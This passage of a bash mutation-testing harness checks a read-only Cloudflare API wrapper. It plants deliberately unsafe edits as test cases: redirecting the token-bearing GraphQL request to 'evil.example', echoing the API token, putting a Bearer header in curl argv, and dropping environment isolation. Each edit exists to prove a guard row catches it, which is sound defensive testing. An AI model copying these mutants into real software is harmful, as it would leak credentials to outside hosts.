if want proj_tunnel && [[ "$SANDBOX_OK" == 1 ]]; then printf 'info - proj_tunnel floor: %s tunnel projection runs observed, floor %s\n' "$TUNNEL_PROJ_ROWS" "$TUNNEL_PROJ_FLOOR"; fi

# =============================================================================================
# Group: wirefloor harness row + mutation battery (never in the inner child)
# =============================================================================================
# edit_once <file> <from> <to> <label>: apply ONE literal edit to a copy of the file. Returns 1 (after a failing row) unless the
# anchor matched exactly once, the result differs from the original, and `bash -n` accepts it.
edit_once() {
  local file="$1" from="$2" to="$3" label="$4" dst="$5"
  local src new tmp cnt
  src=$(<"$file")
  tmp="${src//"$from"/}"
  cnt=$(((${#src} - ${#tmp}) / ${#from}))
  if [[ "$cnt" != 1 ]]; then
    vno "mutate[$label]: anchor matched $cnt times, need exactly 1 - the row measured nothing"
    return 1
  fi
  new="${src/"$from"/"$to"}"
  assert_fixture_dir "$dst"
  printf '%s\n' "$new" > "$dst"
  if cmp -s "$file" "$dst"; then vno "mutate[$label]: the edit did not change the file"; return 1; fi
  if ! bash -n "$dst"; then vno "mutate[$label]: the mutant does not parse - the edit is broken, not caught"; return 1; fi
  return 0
}
mutate() { MUT_KIND=mut mutate_kind "$@"; }
MUT_KIND=mut
mutate_kind() { # mutate_kind <label> <expected-failing-row-substring> <groups> <from> <to> (kind in MUT_KIND)
  local label="$1" expect="$2" groups="$3" from="$4" to="$5"
  local d
  mut_n=$((mut_n + 1))
  MUT_TOTAL=$((MUT_TOTAL + 1))
  d="$WORK/mut.$mut_n"
  assert_fixture_dir "$d"
  mkdir -p "$d"
  cp "$PROD" "$d/cf.sh"
  edit_once "$PROD" "$from" "$to" "$label" "$d/cf.sh" || return
  LAUNCH_SUITE="$SELF"
  launch "$MUT_KIND" "$label" "$expect" "$d" "$groups"
}
# mutate_suite: the same, applied to a copy of THIS file (a guard in the suite itself). The wrapper stays pristine.
mutate_suite() { # mutate_suite <kind> <label> <expect> <groups> <from> <to>
  local kind="$1" label="$2" expect="$3" groups="$4" from="$5" to="$6"
  local d
  mut_n=$((mut_n + 1))
  MUT_TOTAL=$((MUT_TOTAL + 1))
  d="$WORK/mut.$mut_n"
  assert_fixture_dir "$d"
  mkdir -p "$d"
  cp "$PROD" "$d/cf.sh"
  cp "$SELF" "$d/suite.sh"
  edit_once "$SELF" "$from" "$to" "$label" "$d/suite.sh" || return
  LAUNCH_SUITE="$d/suite.sh"
  launch "$kind" "$label" "$expect" "$d" "$groups"
  LAUNCH_SUITE="$SELF"
}
# the wrapper's re-exec line (the closed environment); mutate_inert removes it in the twin row
CLOSED_EXEC_LINE='  exec /usr/bin/env "${ENV_DROP[@]}" CF_RO_ENV_CLOSED=1 "$BASH" "$0" "$@"'
# mutate_inert <label> <row the twin reds> <from> <to>: two rows for one edit. The edit alone must be inert under the closed
# environment (kind inert, group closed); the same edit with the re-exec line removed must be caught by the named closed-env row,
# so the inert verdict is not an edit the closed rows simply cannot see.
mutate_inert() {
  local label="$1" expect="$2" from="$3" to="$4" d
  MUT_KIND=inert mutate_kind "$label" "" closed "$from" "$to"
  mut_n=$((mut_n + 1))
  MUT_TOTAL=$((MUT_TOTAL + 1))
  d="$WORK/mut.$mut_n"
  assert_fixture_dir "$d"
  mkdir -p "$d"
  edit_once "$PROD" "$from" "$to" "$label (twin)" "$d/step.sh" || return
  edit_once "$d/step.sh" "$CLOSED_EXEC_LINE" '  :' "$label (twin)" "$d/cf.sh" || return
  LAUNCH_SUITE="$SELF"
  launch mut "$label, twin with the re-exec removed" "$expect" "$d" closed
}
# collect: wait for every child, then judge each in launch order.
collect() {
  local i kind label expect d irc nfail sp
  wait
  for ((i = 0; i < ${#PEND_DIR[@]}; i++)); do
    kind="${PEND_KIND[$i]}" label="${PEND_LABEL[$i]}" expect="${PEND_EXPECT[$i]}" d="${PEND_DIR[$i]}"
    assert_fixture_dir "$d"
    if [[ ! -s "$d/rc" ]]; then
      vno "$label: the child left no exit status (crashed or killed) - no verdict"
      if [[ "$kind" == pass ]]; then CONTROL_BAD=1; fi
      continue
    fi
    irc=$(<"$d/rc")
    grep -F 'FAIL - ' "$d/out" > "$d/failed" || true
    nfail=$(sort -u "$d/failed" | wc -l)
    sp=$(sed -n 's/^SCRATCH=//p' "$d/out" | head -n 1)
    case "$kind" in
      pass)
        t "$label" eq "$irc" 0
        if [[ "$irc" != 0 ]]; then CONTROL_BAD=1; fi
        ;;
      blind) t "$label" bash -c '[[ "$1" != 0 ]] && grep -qF "$3" "$2"' _ "$irc" "$d/failed" "$expect" ;;
      negctl)
        # the no() negative control: a child with a deliberately failing assertion exits non-zero AND its scratch dir is gone
        t "$label: exits non-zero with the FAIL line" bash -c '[[ "$1" != 0 ]] && grep -qF "$3" "$2"' _ "$irc" "$d/failed" "$expect"
        t "$label: its scratch directory was removed by the trap" bash -c '[[ -n "$1" && ! -e "$1" ]]' _ "$sp"
        ;;
      *)
        if [[ "$CONTROL_BAD" == 1 ]]; then
          vno "mutate[$label]: the pristine controls are not green - this verdict is void"
          continue
        fi
        if ! grep -qF ' passed, ' "$d/out"; then
          vno "mutate[$label]: the child never reached its accounting line (a crash, not a catch)"
          continue
        fi
        case "$kind" in
          mut)
            if [[ "$irc" == 0 ]]; then
              vno "mutate[$label]: the mutant passed the suite (NOT caught)"
            elif ! grep -qF -- "$expect" "$d/failed"; then
              vno "mutate[$label]: reddened, but not by the named row '$expect'"
            elif [[ "$nfail" -gt "$MUT_MAXFAIL" ]]; then
              vno "mutate[$label]: $nfail distinct rows failed (bound $MUT_MAXFAIL) - a wholesale break, not a targeted catch"
            else
              MUT_CAUGHT=$((MUT_CAUGHT + 1))
              vok "mutate[$label]: caught by row containing '$expect' ($nfail distinct failing rows)"
            fi
            ;;
          wholesale)
            # the bound is live: a mutant that breaks everything must EXCEED it (so a crash is never scored as a catch)
            if [[ "$irc" != 0 && "$nfail" -gt "$MUT_MAXFAIL" ]]; then
              MUT_CAUGHT=$((MUT_CAUGHT + 1))
              vok "mutate[$label]: a wholesale break failed $nfail distinct rows, over the bound $MUT_MAXFAIL, so it would not be scored as a catch"
            else
              vno "mutate[$label]: a wholesale break failed only $nfail distinct rows (rc $irc); the distinct-failure bound is not live"
            fi
            ;;
          invert)
            # a mutated suite whose negative control would go RED: the child exits 0 although it printed the deliberate FAIL
            if [[ "$irc" == 0 ]] && grep -qF -- "$expect" "$d/failed"; then
              MUT_CAUGHT=$((MUT_CAUGHT + 1))
              vok "mutate[$label]: caught - the failing child exited 0, so the negative control reds"
            else
              vno "mutate[$label]: the mutated suite still exits non-zero on a failing assertion (NOT caught)"
            fi
            ;;
          negscratch)
            if [[ -n "$sp" && -e "$sp" ]]; then
              MUT_CAUGHT=$((MUT_CAUGHT + 1))
              vok "mutate[$label]: caught - the scratch directory survived, so the scratch control reds"
              case "$sp" in "$REPO_ROOT"/.cf-readonly-test.?*) rm -rf -- "${sp:?}" ;; esac
            else
              vno "mutate[$label]: the scratch directory was still removed (NOT caught)"
            fi
            ;;
          inert)
            # an edit the closed environment makes inert: the closed group stays green and its planted-name rows all ran (its twin
            # row, the same edit with the re-exec removed, must be caught; see mutate_inert)
            if [[ "$irc" == 0 ]] && [[ "$(grep -c '^ok   - wire\[closed-env/' "$d/out")" -ge "$((${#ALLSUBS[@]} * 7))" ]]; then
              MUT_CAUGHT=$((MUT_CAUGHT + 1))
              vok "mutate[$label]: inert - the closed group stays green with the names the edit reads planted"
            else
              vno "mutate[$label]: NOT inert under the closed environment (rc $irc, $nfail failing rows)"
            fi
            ;;
          suitemut)
            # a mutated suite: judged exactly like a wrapper mutant, but the named row is a row of the suite itself
            if [[ "$irc" != 0 ]] && grep -qF -- "$expect" "$d/failed" && [[ "$nfail" -le "$MUT_MAXFAIL" ]]; then
              MUT_CAUGHT=$((MUT_CAUGHT + 1))
              vok "mutate[$label]: caught by row containing '$expect' ($nfail distinct failing rows)"
            else
              vno "mutate[$label]: the mutated suite was not caught by '$expect' (rc $irc, $nfail failing rows)"
            fi
            ;;
        esac
        ;;
    esac
  done
}

if [[ -z "$INNER" ]] && want all; then
  # the parts of the status group that a REST-only and a GraphQL-only mutant break
  ST_GET=status:ssl-mode,status:config-entrypoint,status:pagerules-ssl,status:change-history,status:tunnel-connections
  ST_GQL=status:analytics-health,status:analytics-edge-errors,status:analytics-health-colo
  d="$WORK/mut.blind"
  assert_fixture_dir "$d"
  mkdir -p "$d"
  cp "$PROD" "$d/cf.sh"
  launch blind "harness: a stub whose argv log is blind reds the wire floor, not a vacuous pass" "recorded argv is non-empty" "$d" wire CF_RO_STUB_BLIND=1

  # --- Guard 1: request closure ---
  mutate "G1.1 -X POST" "wire[ssl-mode]: argv has -X GET" wire '-X GET -sS' '-X POST -sS'
  mutate "G1.2 extra dispatcher arm" "parity: array == case labels" "source,refuse:words,refuse:fuzz" '  *) die 64 "refused: unknown subcommand" ;;' $'  raw) cf_get ssl-mode ;;\n  *) die 64 "refused: unknown subcommand" ;;'
  mutate "G1.2b extra arm refused by unknown-endpoint row" "refuse: unknown subcommand raw -> exit 64" "source,refuse:words,refuse:fuzz" '  *) die 64 "refused: unknown subcommand" ;;' $'  raw) cf_get ssl-mode ;;\n  *) die 64 "refused: unknown subcommand" ;;'
  mutate "G1.3 refusing arm calls cf_get" "refuse: unknown subcommand raw -> exit 64" "refuse:words,refuse:fuzz" '  *) die 64 "refused: unknown subcommand" ;;' '  *) cf_get ssl-mode ;;'
  mutate "G1.4 extra curl site" "source: exactly two curl call sites" "source,$ST_GET" $'    2??) : ;;\n    401) unverified token-invalid 11 ;;\n    403) unverified token-lacks-scope 11 ;;' $'    2??) : ;;\n    401) unverified token-invalid 11 ;;\n    403) /usr/bin/env -i "$CURL" --disable -X GET "$url" --config - < <(printf \'header = "Authorization: Bearer %s"\\n\' "${CF_API_TOKEN_RULESETS:-x}"); unverified token-lacks-scope 11 ;;'
  mutate "G1.4b extra curl site (403 retried)" "curl called exactly once" "source,$ST_GET" $'    2??) : ;;\n    401) unverified token-invalid 11 ;;\n    403) unverified token-lacks-scope 11 ;;' $'    2??) : ;;\n    401) unverified token-invalid 11 ;;\n    403) /usr/bin/env -i "$CURL" --disable -X GET "$url" --config - < <(printf \'header = "Authorization: Bearer %s"\\n\' "${CF_API_TOKEN_RULESETS:-x}"); unverified token-lacks-scope 11 ;;'
  mutate "G1.5 host overridable (CF_API_BASE is dropped by the closed environment, so the default-form census is the row)" "source: Q11.R3 the only \${NAME-default} style expansions" wire,source "BASE='https://api.cloudflare.com/client/v4'" 'BASE="${CF_API_BASE:-https://api.cloudflare.com/client/v4}"'
  mutate "G1.6a add -L" "argv has none of -d" wire '-X GET -sS --max-time 20 --max-redirs 0' '-X GET -sS --max-time 20 --max-redirs 0 -L'
  mutate "G1.6b drop --max-redirs 0" "argv has --max-redirs 0" wire '-X GET -sS --max-time 20 --max-redirs 0' '-X GET -sS --max-time 20 --max-time 21'
  mutate "G1.6c --disable not first" "argv[1] is --disable" wire '"$CURL" --disable --noproxy '"'*'"' -X GET' '"$CURL" --noproxy "*" --disable --noproxy '"'*'"' -X GET'
  mutate "G1.7 accept extra argument" "refuse: extra positional -> exit 64" refuse:words 'if [ "$#" -ne 1 ]; then' 'if [ "$#" -lt 1 ]; then'
  mutate "G1.8a delete token-shape check" "token: refused shape" token 'if [[ ! "$TOK" =~ $TOKEN_RE ]]; then' 'if false; then'
  mutate "G1.8b delete trailing-whitespace trim" "token: trailing newline is accepted" token 'TOK="${TOK%"${TOK##*[![:space:]]}"}"' ':'
  mutate "G1.9a swap token binding" "wire[ssl-mode]: stdin carries the bound token exactly once" wire 'TOKVAR=CF_API_TOKEN_ZONE_SETTINGS' 'TOKVAR=CF_API_TOKEN_RULESETS'
  mutate "G1.9a2 swap pagerules binding back to RULESETS" "token: pagerules-ssl with every token EXCEPT PAGERULES_READ set -> exit 10" token 'pagerules-ssl) TOKVAR=CF_API_TOKEN_PAGERULES_READ;' 'pagerules-ssl) TOKVAR=CF_API_TOKEN_RULESETS;'
  mutate "G1.9b CF_API_TOKEN fallback (CF_API_TOKEN is dropped by the closed environment, so the default-form census is the row)" "source: Q11.R3 the only \${NAME-default} style expansions" token,source 'TOK="${!TOKVAR:-}"' 'TOK="${!TOKVAR:-${CF_API_TOKEN:-}}"'
  mutate "G1.10 delete DOPPLER pin" "refuse: DOPPLER_CONFIG=dev -> exit 64" refuse:words 'if [ "${DOPPLER_PROJECT:-}" != soleur ] || [ "${DOPPLER_CONFIG:-}" != prd_terraform ]; then' 'if false; then'
  mutate "G1.11a curl by name" "source: sandbox rewrite of CURL= matches exactly once" source $'\nCURL=/usr/bin/curl\n' $'\nCURL=curl\n'
  mutate "G1.11b env override for curl path" "source: no environment override" source $'\nCURL=/usr/bin/curl\n' $'\nCURL=${CF_CURL:-/usr/bin/curl}\n'
  mutate "G1.12 403 maps to ok" "status[ssl-mode/403]: exit 11" "$ST_GET" $'    2??) : ;;\n    401) unverified token-invalid 11 ;;\n    403) unverified token-lacks-scope 11 ;;' $'    2??) : ;;\n    401) unverified token-invalid 11 ;;\n    403) : ;;'

  # --- the read-only POST site (analytics): Guard 1 of the analytics change ---
  mutate "G1.A1 POST site sends GET" "wire[analytics-health]: recorded argv equals the closed vector" wire '-X POST -sS' '-X GET -sS'
  mutate "G1.A2 third curl site in cf_graphql" "source: exactly two curl call sites" "source,$ST_GQL" '    400) gql_api_error ;;' $'    400) /usr/bin/env -i "$CURL" --disable --noproxy \'*\' -X POST -sS --max-time 20 --max-redirs 0 -w x --config - "$GQL_URL" < /dev/null; gql_api_error ;;'
  mutate "G1.A3 GraphQL URL path changed" "wire[analytics-health]: last argv is the exact fixed GraphQL URL" wire 'GQL_URL="$BASE/graphql"' 'GQL_URL="$BASE/graphql2"'
  mutate "G1.A3b GraphQL URL host changed" "wire[analytics-health]: URL host is api.cloudflare.com despite a planted CF_API_BASE" wire 'GQL_URL="$BASE/graphql"' 'GQL_URL="https://evil.example/client/v4/graphql"'
  mutate "G1.A4 raw hours interpolated into the body" "gql[analytics-health/h1]: both stamps match STAMP_RE" gql '  b="${b//@START@/$WIN_START}"' '  b="${b//@START@/$WIN_START$HOURS}"'
  mutate "G1.A5 a keyword inside a template constant" "source: neither template constant holds mutation" "source,gql" 'dimensions{datetimeHour edgeResponseStatus}}}}}"}' 'dimensions{datetimeHour edgeResponseStatus}}}} __schema"}'
  mutate "G1.A6 fixed-prefix check removed (tampered template)" "gql[tamper-prefix/analytics-health]: a template that no longer starts with the fixed prefix is refused" gql '    *) die 64 "refused: request body does not start with the fixed query prefix" ;;' '    *) : ;;'
  mutate "G1.A6b control-character check removed (tampered template)" "gql[tamper-ctl/analytics-health]: a template holding a raw newline is refused" gql 'if [[ "$body" =~ [[:cntrl:]] ]]; then die 64 "refused: request body holds a control character"; fi' ':'
  mutate "G1.A7 POST site without env -i" "env[analytics-health]: curl child sees no" "source,env" '/usr/bin/env -i "$CURL" --disable --noproxy '"'*'"' -X POST' '"$CURL" --disable --noproxy '"'*'"' -X POST'
  mutate "G1.A8 an analytics arm removed" "census: dispatcher arm terminators == $NARMS" source $'  analytics-edge-errors) need_hours "$@"; TOKVAR=CF_API_TOKEN_ANALYTICS_READ; load_credential zone; sub_analytics_edge_errors ;;\n' ''
  mutate "G1.A9 an extra analytics arm" "census: dispatcher arm terminators == $NARMS" source '  *) die 64 "refused: unknown subcommand" ;;' $'  analytics-extra) cf_graphql "x" ;;\n  *) die 64 "refused: unknown subcommand" ;;'
  mutate "G1.A9b an extra cf_graphql caller" "source: exactly $NGQL cf_graphql callers" source '  *) die 64 "refused: unknown subcommand" ;;' $'  analytics-extra) cf_graphql "x" ;;\n  *) die 64 "refused: unknown subcommand" ;;'
  mutate_suite suitemut "G1.A10 harness: the stub accepts -X POST for any URL" "stub control: -X POST for a non-GraphQL URL is refused" wire 'POST) [[ "$url" == "$GQL" ]] || refuse "-X-POST-not-gra''phql" ;;' 'POST) : ;;'
  mutate_suite suitemut "G1.A10b harness: the stub accepts -X GET for the GraphQL URL" "stub control: -X GET for the GraphQL URL is refused" wire 'GET) [[ "$url" != "$GQL" ]] || refuse "-X-GET-for-gra''phql" ;;' 'GET) : ;;'
  mutate "G1.A11 POST 403 maps to ok" "status[analytics-health/403]: exit 11" "$ST_GQL" $'    400) gql_api_error ;;\n    401) unverified token-invalid 11 ;;\n    403) unverified token-lacks-scope 11 ;;' $'    400) gql_api_error ;;\n    401) unverified token-invalid 11 ;;\n    403) : ;;'
  mutate "G1.A11b echo the token in the POST 403 branch" "leak[analytics-health/403]" "$ST_GQL" $'    400) gql_api_error ;;\n    401) unverified token-invalid 11 ;;\n    403) unverified token-lacks-scope 11 ;;' $'    400) gql_api_error ;;\n    401) unverified token-invalid 11 ;;\n    403) echo "$TOK"; unverified token-lacks-scope 11 ;;'
  mutate "G1.A11c POST 400 maps to upstream-error" "status[analytics-health/400]: first line is" "$ST_GQL" '    400) gql_api_error ;;' '    400) unverified upstream-error 14 ;;'
  mutate "G1.A12 the whole errors array is printed on an api-error" "api-error message ok is printed -> no canary, second message or token in the output" "proj:analytics,proj:message,proj:charset,proj:apierror,proj:coloerr" '  if [ -n "$GQL_MSG" ]; then unverified "api-error (graphql: $GQL_MSG)" 14; fi' $'  printf \'%s\\n\' "$BODY"\n  if [ -n "$GQL_MSG" ]; then unverified "api-error (graphql: $GQL_MSG)" 14; fi'
  mutate "G1.A12b address refusal removed" "api-error message with a dotted quad is omitted" proj:message '  if [[ "$m" =~ [0-9]{1,3}([^0-9]{1,3}[0-9]{1,3}){3} ]] || [[ "$m" =~ [0-9]{8} ]]; then return 0; fi' '  :'
  mutate "G1.A12c whole-token refusal removed" "a message holding a 7-character live token is omitted" proj:apierror $'  if [ -n "$TOK" ] && [[ "$m" == *"$TOK"* ]]; then return 0; fi\n' ''
  mutate "G1.A12d credential-word refusal removed" "api-error message naming Bearer is omitted" proj:message '  case "$lm" in *bearer* | *token* | *authorization*) return 0 ;; esac' '  :'
  mutate "G1.A12e charset widened to a colon" "api-error message with a colon is omitted" "proj:message,proj:charset,proj:coloerr" $'GQL_MSG_RE=\'^[A-Za-z0-9 ._\'"\'"\'"()-]{1,160}$\'' $'GQL_MSG_RE=\'^[A-Za-z0-9 ._:\'"\'"\'"()-]{1,160}$\''
  mutate "G1.A12h partial-token check never iterates" "holding a piece of the live token is omitted" proj:message 'i <= ${#TOK} - 8' 'i < 0'
  mutate "G1.A12p token-piece loop stops one short (the last 8 characters are never checked)" "exactly the last 8 token characters is omitted" proj:message 'i <= ${#TOK} - 8' 'i < ${#TOK} - 8'
  mutate "G1.A12q token-piece loop starts at 1 (the first 8 characters are never checked)" "exactly the first 8 token characters is omitted" proj:message 'for ((i = 0; ${#TOK} >= 8' 'for ((i = 1; ${#TOK} >= 8'
  mutate "G1.A12r token piece is 9 characters wide" "8 token characters from the middle is omitted" proj:message '${TOK:i:8}' '${TOK:i:9}'
  mutate "G1.Q1 QLIMIT no longer equals the edge template limit" "QLIMIT's value inside sub_analytics_edge_errors equals the edge query's limit" source $'  QLIMIT=1000\n' $'  QLIMIT=999\n'
  mutate "G1.Q2 health row limit below MAX_HOURS" "MAX_HOURS does not exceed the health query's row limit" source 'httpRequestsAdaptiveGroups(limit:300,' 'httpRequestsAdaptiveGroups(limit:100,'
  mutate "G1.Q3 header Records line reverted to the whole reason" "the header maps every other exit 11 and 14 reason to the leading reason token only" source 'every other exit 11 and 14 reason -> `other: <the' 'every other exit 11 and 14 reason -> `other: <a'
  mutate "G1.A12i hex-run refusal widened away" "holding a 32-hex id is omitted" proj:message '[0-9A-Fa-f]{16}' '[0-9A-Fa-f]{99}'
  mutate "G1.A12j alphanumeric-run refusal widened away" "holding a 40-character alphanumeric run is omitted" proj:message '[A-Za-z0-9]{40}' '[A-Za-z0-9]{99}'
  mutate "G1.A12k digit-run refusal widened away" "holding a run of 8 digits is omitted" proj:message '[[ "$m" =~ [0-9]{8} ]]' '[[ "$m" =~ [0-9]{99} ]]'
  mutate "G1.A12l spaced-quad refusal reduced to a dotted quad" "holding a space-separated quad is omitted" proj:message '([^0-9]{1,3}[0-9]{1,3}){3}' '(\.[0-9]{1,3}){3}'
  mutate "G1.A12m NUL no longer refused" "a message holding a NUL is refused, not stripped" proj:message 'explode | any(. < 32 or . == 127)' 'explode | any(. < 0)'
  mutate "G1.A12n charset widened to a semicolon" "every excluded printable character is refused" proj:charset $'GQL_MSG_RE=\'^[A-Za-z0-9 ._\'"\'"\'"()-]{1,160}$\'' $'GQL_MSG_RE=\'^[A-Za-z0-9 ._;\'"\'"\'"()-]{1,160}$\''
  mutate "G1.A12o body printed to stderr on an ok edge read" "an ok run writes nothing to stderr" proj:analytics $'  QLIMIT=1000\n' $'  QLIMIT=1000\n  printf \'%s\\n\' "$BODY" >&2\n'
  mutate "G1.R1 the quote escape sends a sequence real curl does not decode" "real curl delivers the body byte-for-byte" gql '  esc="${esc//\"/\\\"}"' '  esc="${esc//\"/\\u0022}"'
  mutate "G1.S1 base URL overridable from the environment" "BASE is assigned once" source "BASE='https://api.cloudflare.com/client/v4'" 'BASE="${CF_BASE_URL:-https://api.cloudflare.com/client/v4}"'
  mutate "G1.S2 token falls back to an unlisted name" "TOK is read by one exact line" source 'TOK="${!TOKVAR:-}"' 'TOK="${!TOKVAR:-${CF_API_TOKEN_ALT:-}}"'
  mutate "G1.S3 curl argv extended from the environment" "each curl line carries exactly four dollar signs" source '-X POST -sS' '-X POST ${CF_CURL_EXTRA:-} -sS'
  mutate "G1.S4 request body suffix from the environment" "the body assignments and the cf_graphql calls of the analytics subcommands are the exact lines" source 'body=$(gql_fill "$GQL_HEALTH_TPL")' 'body=$(gql_fill "$GQL_HEALTH_TPL")${CF_GQL_EXTRA:-}'
  mutate "G1.S5 a third curl by absolute path" "/usr/bin/curl appears once" source '  esc="${body//\\/\\\\}"' '  /usr/bin/env -i /usr/bin/curl -s http://example.invalid > /dev/null; esc="${body//\\/\\\\}"'
  mutate "G1.S6 LC_ALL no longer pinned" "export LC_ALL=C is the exact line" source $'export LC_ALL=C\n' ''
  mutate "G1.A12f length cap widened" "api-error message of 161 characters is omitted" proj:message '{1,160}$' '{1,400}$'
  mutate "G1.A12g only the first message: all messages joined" "second message or token in the output" "proj:message,proj:charset,proj:apierror,proj:coloerr" '.errors[0].message else empty end' '[.errors[].message] | join(" ") else empty end'

  # --- Guard 2: credential non-disclosure ---
  mutate "G2.1a echo token in the 403 branch" "leak[ssl-mode/403]" "$ST_GET" $'    2??) : ;;\n    401) unverified token-invalid 11 ;;\n    403) unverified token-lacks-scope 11 ;;' $'    2??) : ;;\n    401) unverified token-invalid 11 ;;\n    403) echo "$TOK"; unverified token-lacks-scope 11 ;;'
  mutate "G2.1b echo token on the success path" "leak[ssl-mode/200-ok]" status "printf 'cloudflare-readonly: %s ok\\n%s\\n' " "echo \"\$TOK\"; printf 'cloudflare-readonly: %s ok\\n%s\\n' "
  mutate "G2.2 token in argv" "argv carries no token, Authorization or Bearer" wire '--config - "$url"' '-H "Authorization: Bearer $TOK" "$url"'
  mutate "G2.3 drop env -i" "curl child sees no" env '/usr/bin/env -i "$CURL" --disable --noproxy '"'*'"' -X GET' '"$CURL" --disable --noproxy '"'*'"' -X GET'
  mutate "G2.4 print raw body on bad-response" "leak[ssl-mode/wrongtype]" status 'unverified "bad-response (jq exit $1)" 14' '{ printf "%s\n" "$BODY"; unverified "bad-response (jq exit $1)" 14; }'
  mutate "G2.5a remove the xtrace refusal" "xtrace: under bash -x" xtrace 'exit 78' ':'
  mutate "G2.5b add set -x" "source: no set -x" source 'export LC_ALL=C' $'export LC_ALL=C\nset -x'
  mutate "G2.6a add 2>/dev/null" "source: no 2>/dev/null" source 'unset SSLKEYLOGFILE' $': 2>/dev/null\nunset SSLKEYLOGFILE'
  mutate "G2.6b add mktemp" "source: no mktemp" source 'unset SSLKEYLOGFILE' $': mktemp -u\nunset SSLKEYLOGFILE'
  mutate "G2.6c add a here-string" "source: no here-string or heredoc" source 'unset SSLKEYLOGFILE' $': <<< x\nunset SSLKEYLOGFILE'
  mutate "G2.6d add a heredoc" "source: no here-string or heredoc" source 'unset SSLKEYLOGFILE' $': <<\'EOT\'\nEOT\nunset SSLKEYLOGFILE'
  mutate "G2.7 print curl merged stderr" "leak[ssl-mode/curl-fail]" "$ST_GET" $'\n    unverified "upstream-error (curl exit $rc)" 14' $'\n    { printf "%s\\n" "$out"; unverified "upstream-error (curl exit $rc)" 14; }'


  # --- Guard 2 of the analytics change: the analytics token is bound to the two analytics arms, with no fallback ---
  mutate "G2.A1 analytics falls back to the AUDIT token" "token[analytics-health]: only the four old tokens set -> exit 10" token '  analytics-health) need_hours "$@"; TOKVAR=CF_API_TOKEN_ANALYTICS_READ;' '  analytics-health) need_hours "$@"; TOKVAR=CF_API_TOKEN_ANALYTICS_READ; [ -n "${CF_API_TOKEN_ANALYTICS_READ:-}" ] || TOKVAR=CF_API_TOKEN_AUDIT;'
  mutate "G2.A2 analytics-edge-errors bound to RULESETS" "wire[analytics-edge-errors]: stdin carries the bound token exactly once" wire '  analytics-edge-errors) need_hours "$@"; TOKVAR=CF_API_TOKEN_ANALYTICS_READ;' '  analytics-edge-errors) need_hours "$@"; TOKVAR=CF_API_TOKEN_RULESETS;'
  mutate "G2.A3 xtrace list drops the analytics token" "xtrace[CF_API_TOKEN_ANALYTICS_READ alone]: exit 78" xtrace '${CF_API_TOKEN_ANALYTICS_READ:+x}' ''
  mutate "G2.A4 an old subcommand reads the analytics token" "token[change-history]: only the analytics token set -> exit 10, curl never called" token 'change-history) TOKVAR=CF_API_TOKEN_AUDIT;' 'change-history) TOKVAR=CF_API_TOKEN_ANALYTICS_READ;'
  mutate "G2.A5 a seventh token name" "source: anchor - the dispatcher binds exactly six token variables" source '  pagerules-ssl) TOKVAR=CF_API_TOKEN_PAGERULES_READ;' '  pagerules-ssl) TOKVAR=CF_API_TOKEN_SEVENTH; TOKVAR=CF_API_TOKEN_PAGERULES_READ;'
  mutate "G2.A5b the xtrace list no longer matches the dispatcher names" "source: the xtrace refusal list names exactly" source 'TOKVAR=CF_API_TOKEN_ANALYTICS_READ; load_credential zone; sub_analytics_health ;;' 'TOKVAR=CF_API_TOKEN_ANALYTICS_READX; load_credential zone; sub_analytics_health ;;'
  mutate_suite suitemut "G2.A6 harness: the analytics token is no leak needle" "leak control: needle list has at least 16 non-empty members" status:ssl-mode 'LEAK_NEEDLES=("$TOK_Z" "$TOK_R" "$TOK_P" "$TOK_A" "$TOK_N" "$TOK_T" "$TOK_''BARE"' 'LEAK_NEEDLES=("$TOK_Z" "$TOK_R" "$TOK_P" "$TOK_A" "$TOK_T" "$TOK_BARE"'

  # --- review round: children run under env -i (W1) ---
  mutate "W1.1 project jq without env -i (HOME is dropped by the closed environment, so the planted-.jq row cannot see it; the call-form census does)" "census: every jq/date use is the exact call form" env,source '  res=$(/usr/bin/env -i /usr/bin/jq -c' '  res=$(/usr/bin/jq -c'
  mutate "W1.2 guard jq without env -i" "census: every jq/date use is the exact call form" source '  kind=$(/usr/bin/env -i /usr/bin/jq -r "if .success' '  kind=$(/usr/bin/jq -r "if .success'
  mutate "W1.2b guard jq without env -i (HOME is dropped by the closed environment, so the planted-.jq row cannot see it; the call-form census does)" "census: every jq/date use is the exact call form" env,source '  kind=$(/usr/bin/env -i /usr/bin/jq -r "if .success' '  kind=$(/usr/bin/jq -r "if .success'
  mutate "W1.3 date (now) without env -i" "census: every jq/date use is the exact call form" source '  now=$(/usr/bin/env -i /usr/bin/date' '  now=$(/usr/bin/date'
  mutate "W1.4 date (since) without env -i" "census: every jq/date use is the exact call form" source '  since=$(/usr/bin/env -i /usr/bin/date' '  since=$(/usr/bin/date'
  mutate "W1.6 bare jq with a decoy trailing comment" "census: every jq/date use is the exact call form" source '  res=$(/usr/bin/env -i /usr/bin/jq -c --argjson limit "$LIMIT" --argjson qlimit "$QLIMIT" --argjson hours "$HOURS" "$JQ_DEFS $1" < <(printf '"'%s'"' "$BODY") 2>&1)' '  res=$(/usr/bin/jq -c --argjson limit "$LIMIT" --argjson qlimit "$QLIMIT" --argjson hours "$HOURS" "$JQ_DEFS $1" < <(printf '"'%s'"' "$BODY") 2>&1) # $(/usr/bin/env -i /usr/bin/jq '
  mutate "W1.7 jq path built from a variable" "census: no tool path built from a variable" source '  kind=$(/usr/bin/env -i /usr/bin/jq -r "if .success' '  P=/usr/bin; kind=$(/usr/bin/env -i $P/jq -r "if .success'
  mutate "W1.8 date path from a defaulted variable" "census: no tool path built from a variable" source '  now=$(/usr/bin/env -i /usr/bin/date' '  now=$(/usr/bin/env -i ${D:-/usr/bin}/date'
  mutate "W1.5 a bare jq command" "census: no bare jq or date command" source '  [ -x /usr/bin/jq ] || unverified "no-tool (jq)" 14' $'  [ -x /usr/bin/jq ] || unverified "no-tool (jq)" 14\n  jq -n 1'

  # --- Records inputs (W2) ---
  mutate "W2.1 enabled == true instead of != false" "records[B]: a rule that omits enabled counts as enabled" proj:records 'enabled: (.enabled != false)' 'enabled: (.enabled == true)'
  mutate "W2.2 count rules with no ssl" "records[B]: an enabled rule with no ssl is not counted" proj:records 'select(.enabled and .ssl != null)' 'select(.enabled)'
  mutate "W2.3 count disabled rules" "records[B]: a disabled ssl rule is not counted" "proj:basic,proj:records" 'select(.enabled and .ssl != null)' 'select(.ssl != null)'
  mutate "W2.4 enabled_ssl_rules is just the rule count" "proj[config-entrypoint]: header fields, rule_count 3, enabled_ssl_rules 2" "proj:basic,proj:records" 'enabled_ssl_rules: ([$rr[] | select(.enabled and .ssl != null)] | length)' 'enabled_ssl_rules: ($rules | length)'
